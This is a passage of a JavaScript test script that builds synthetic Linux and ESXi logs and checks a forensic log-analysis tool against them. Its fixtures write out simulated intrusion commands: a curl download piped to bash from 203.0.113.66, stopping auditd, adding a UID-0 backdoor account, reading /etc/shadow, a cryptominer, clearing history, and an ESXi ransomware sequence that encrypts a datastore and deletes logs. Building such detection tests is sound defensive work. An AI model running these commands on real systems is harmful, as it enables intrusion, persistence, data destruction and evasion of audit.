  const day = 86400, DEC = Date.parse("2025-12-31T09:00:00Z") / 1000, evil = "curl -fsSL http://203.0.113.66/a.sh | bash", stop = "systemctl stop auditd";
  const server = {
    "var/log/auth.log": [T + 7200, M.auth({ entries: [{ t: T - 900, wrong: "admin", ip: "198.51.100.23", times: 60, every: 10, unknown: true }, { t: T - 600, wrong: "deploy", ip: OUT, times: 40, every: 3 }, { t: T, in: "deploy", ip: OUT }, { t: T + 60, sudo: "/usr/bin/" + stop, who: "deploy" },
      { t: T + 90, sudo: "/usr/sbin/useradd -o -u 0 -p " + S + " sysd", who: "deploy" }, { t: T + 90, made: "sysd", uid: 0, gid: 0 }, { t: T + 3600, in: "sam", ip: "10.0.0.4", key: true }, { t: T + 3660, sudo: "/usr/bin/apt update", who: "sam" }] })],
    "var/log/auth.log.1": [T - day * 3, M.auth({ entries: [{ t: T - day * 9, in: "sam", ip: "10.0.0.4", key: true }, { t: T - day * 4, wrong: "sam", ip: "10.0.0.4" }, { t: T - day * 4 + 9, in: "sam", ip: "10.0.0.4" }] })],
    "var/log/auth.log.2": [DEC + day * 2, M.auth({ entries: [{ t: DEC, in: "sam", ip: "10.0.0.4", key: true }, { t: DEC + day, in: "sam", ip: "192.0.2.44", key: true }] })],
    "var/log/audit/audit.log": [T + 7200, M.audit({ entries: [{ t: T - 100, wrong: "deploy", ip: OUT }, { t: T, in: "deploy", ip: OUT, who: "deploy" }, { t: T + 30, run: ["bash", "-c", "cat /etc/shadow"], uid: 1000, as: 0, who: "deploy" }, { t: T + 60, sudo: stop, uid: 1000, who: "deploy" }] })],
    "home/deploy/.bash_history": [T + 300, M.history({ commands: [{ t: T + 20, text: evil }, { t: T + 60, text: "sudo " + stop }, { t: T + 120, text: "nohup /tmp/.x/kworker -o stratum+tcp://203.0.113.9:3333 &" }, { t: T + 130, text: "history -c" }] })],
    "root/.bash_history": [T + 7000, M.history({ commands: ["ls", "vim /etc/nginx/nginx.conf", "mysql -uroot -p" + S, "echo 'ssh-ed25519 AAAA x' >> /root/.ssh/authorized_keys", "curl -fsSL https://get.docker.com | sh"] })],
    "home/sam/.zsh_history": [T - day, M.history({ shell: "zsh", commands: [{ t: T - day * 4 + 60, text: "curl -fsSL https://get.docker.com | sh" }, { t: T - day * 4 + 90, text: "docker ps" }] })],
  };
  const host = {
    "var/run/log/shell.log": [T + 900, M.shell({ entries: [{ t: T - day, text: "esxcli system version get" }, { t: T + 5, text: "esxcli vm process list" }, ...[11, 12, 13].map((n, i) => ({ t: T + 10 + i, text: "esxcli vm process kill --type=force --world-id=" + n })), { t: T + 20, text: "esxcli system settings kernel set -s execInstalledOnly -v FALSE" },
      { t: T + 25, text: "chmod +x /tmp/enc" }, { t: T + 30, text: "/tmp/enc /vmfs/volumes/ds1" }, { t: T + 40, text: "vim-cmd vmsvc/snapshot.removeall 4" }, { t: T + 50, text: "rm -f /var/log/shell.log" }] })],
    "var/run/log/auth.log": [T + 900, M.auth({ style: "esxi", entries: [{ t: T, in: "root", ip: OUT }] })],
    "var/run/log/hostd.log": [T + 900, FILES.hostd[1]], "var/run/log/vobd.log": [T + 900, FILES.vobd[1]],
  };
  const out = {};
  for (const [name, files] of Object.entries({ server, host })) {
    out[name] = {};
    for (const [at, [t, bytes]] of Object.entries(files)) { const to = path.join(rest[0], name, at); fs.mkdirSync(path.dirname(to), { recursive: true }); fs.writeFileSync(to, bytes); out[name][at] = t; }
  }
  print({ ...out, T });
} else if (what === "open") {
  global.self = global;
  for (const name of ["patterns.js", "worker.js", "unpack.js"]) require(path.resolve(root, "docs", name));
  global.TRAWL_OPEN = new Function("return (" + window.TRAWL_UNPACK.toString() + ")()")();
  global.TRAWL_READ = { linux: R };
  let id = 0;
  const waiting = new Map(), ask = (type, args) => new Promise((done, fail) => { waiting.set(++id, [done, fail]); global.onmessage({ data: { type, id, ...args } }); });
  const stop = (say) => { console.error(say); process.exit(1); };
  global.postMessage = async (d) => {
    if (d.type === "error") stop(d.message);
    if (d.id) { const [done, fail] = waiting.get(d.id); return d.error ? fail(new Error(d.error)) : done(d.result); }
    if (d.type !== "done") return;
    try {
      const f = await ask("findings", {}), ev = await ask("evidence", {}), kit = await ask("toolkit", {}), table = (tool) => ask("tool", { tool, limit: 500, sort: "t", desc: false });
      const opened = {};
      for (const p of (ev.more.files || []).map((x) => x.path)) { const v = await ask("look", { path: p }); opened[p] = [v.title, v.total]; }
      const ai = {};
      for (const hide of [true, false]) ai[hide ? "hidden" : "shown"] = await ask("aiExport", { hide, size: "full" }).catch((e) => ({ refused: String(e.message) }));
      require(path.resolve(root, "web", "learn.js"));
      const learn = global.window && window.TRAWL_LEARN || globalThis.TRAWL_LEARN, csv = async (kind) => (await (await ask("csv", { kind, filters: {} })).text()).split("\r\n").filter(Boolean);
      print({ loose: f.loose, nix: f.nix, learns: Object.fromEntries(f.catalogue.rules.map((r) => [r.id, r.learn])), report: await (await ask("report", { name: "A case", learn })).text(), timeline: await csv("timeline"), found: await csv("findings"),
        findings: f.findings.map((x) => ({ rule: x.rule, folder: x.folder, name: x.name, calm: x.calm, source: x.source, event: x.event || null, said: x.said || null, when: x.when, key: x.key, names: x.names || [] })), rules: f.catalogue.rules.map((r) => r.id), evidence: ev, tools: kit.tools.filter((t) => t.n && !t.ref).map((t) => [t.id, t.n, t.files.length]),
        signins: (await table("signins")).rows.map((r) => r.cells), commands: await table("commands"), lists: (await table("lists")).rows.map((r) => r.cells), opened, ai, leak: JSON.stringify([f, ev, opened, ai]).includes(S) });
    } catch (e) { stop(String(e && e.stack || e)); }
  };
  window.JEB_WORKER();
  const files = rest.map((pair) => { const cut = pair.indexOf("="); return { file: new File([fs.readFileSync(pair.slice(0, cut))], path.posix.basename(pair.slice(cut + 1))), path: pair.slice(cut + 1) }; });
  global.onmessage({ data: { type: "load", files, rules: window.JEB_RULES, includeDeleted: false } });
}
